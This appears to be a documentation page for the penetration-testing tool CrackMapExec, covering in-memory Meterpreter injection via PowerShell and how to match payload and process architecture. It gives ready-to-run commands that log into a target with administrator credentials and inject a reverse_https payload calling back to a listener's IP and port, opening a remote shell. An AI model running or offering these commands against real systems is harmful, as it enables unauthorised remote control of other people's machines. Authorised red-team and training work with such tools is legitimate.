#Meterpreter Injection
CrackMapExec automates in-memory Meterpreter injection using PowerShell: in the following example we're injecting a Meterpreter ```reverse_https``` payload, using the ```--met-options``` flag we specify the listeners IP and port:

```
python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --inject met_reverse_https --met-options 172.16.112.1 9000
```
#Dealing with System Architectures (Important! Please read!)
CrackMapExec (or the underlying PowerSploit script for that matter) has no way of detecting if the architecture of the PowerShell process and payload you're injecting match.
By default, on a 64-bit Windows system a 64-bit PowerShell process is created which will crash if you inject a 32-bit payload and vice-versa. Unless you're injecting a 64-bit payload, you should always use the ```--force-ps32``` flag when targeting a 64-bit OS to create a 32-bit PowerShell process.

Example:
```
python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --force-ps32 --inject met_reverse_https --met-options 172.16.112.1 9000
```
